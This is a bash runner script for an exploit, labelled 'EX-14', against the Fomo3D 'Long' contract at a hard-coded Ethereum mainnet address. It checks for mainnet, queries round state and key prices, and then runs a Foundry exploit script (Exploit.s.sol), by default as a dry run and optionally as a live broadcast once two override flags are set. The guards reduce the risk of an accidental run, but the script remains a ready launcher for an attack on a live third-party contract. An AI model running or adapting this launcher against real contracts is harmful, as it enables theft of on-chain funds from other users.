#!/usr/bin/env bash
# EX-14 Fomo3D guarded runner. Default is DRY-RUN (no transaction is broadcast).
# Required env: RPC_URL, PRIVATE_KEY, PHASE=BUY|WITHDRAW
# Live broadcast: --broadcast plus CONFIRM_EXECUTE=yes and ACK_BELOW_5USD=yes
set -euo pipefail
DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
MODE="${1:---dry-run}"
: "${RPC_URL:?set RPC_URL (Ethereum mainnet RPC; never commit key-bearing URLs)}"
: "${PRIVATE_KEY:?set PRIVATE_KEY in env}"
PHASE="${PHASE:-BUY}"
case "$PHASE" in BUY|WITHDRAW) ;; *) echo "ABORT: PHASE must be BUY or WITHDRAW"; exit 2;; esac

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [ "$CHAIN_ID" != "1" ]; then echo "ABORT: chain id $CHAIN_ID != 1 (Ethereum mainnet)"; exit 3; fi
LONG=0xA62142888ABa8370742bE823c1782D17A0389Da1
RID="$(cast call "$LONG" 'rID_()(uint256)' --rpc-url "$RPC_URL" | awk '{print $1}')"
echo "EX-14 preflight: chain=$CHAIN_ID Long=$LONG rID=$RID phase=$PHASE"
cast call "$LONG" 'round_(uint256)((uint256,uint256,uint256,bool,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256))' "$RID" --rpc-url "$RPC_URL"
COST="$(cast call "$LONG" 'iWantXKeys(uint256)(uint256)' 1000000000000000000 --rpc-url "$RPC_URL")"
echo "1-key buy cost (wei): $COST"
echo "NOTE: live best-case net is ~\$1.34 (< \$5). This is a NO-GO dossier; broadcast requires acknowledgment."

export PHASE
if [ "$MODE" = "--broadcast" ]; then
  if [ "${CONFIRM_EXECUTE:-}" != "yes" ]; then echo "ABORT: set CONFIRM_EXECUTE=yes to broadcast"; exit 4; fi
  if [ "${ACK_BELOW_5USD:-}" != "yes" ]; then echo "ABORT: NO-GO guard: set ACK_BELOW_5USD=yes to override sub-\$5 guard"; exit 5; fi
  export EXECUTE_MODE=1
  echo "LIVE BROADCAST requested for PHASE=$PHASE"
  cd "$DIR"
  forge script Exploit.s.sol:Exploit --rpc-url "$RPC_URL" --broadcast -vvvv
else
  export EXECUTE_MODE=0
  echo "DRY-RUN (no broadcast). Simulating PHASE=$PHASE ..."
  cd "$DIR"
  forge script Exploit.s.sol:Exploit --rpc-url "$RPC_URL" -vvvv
fi
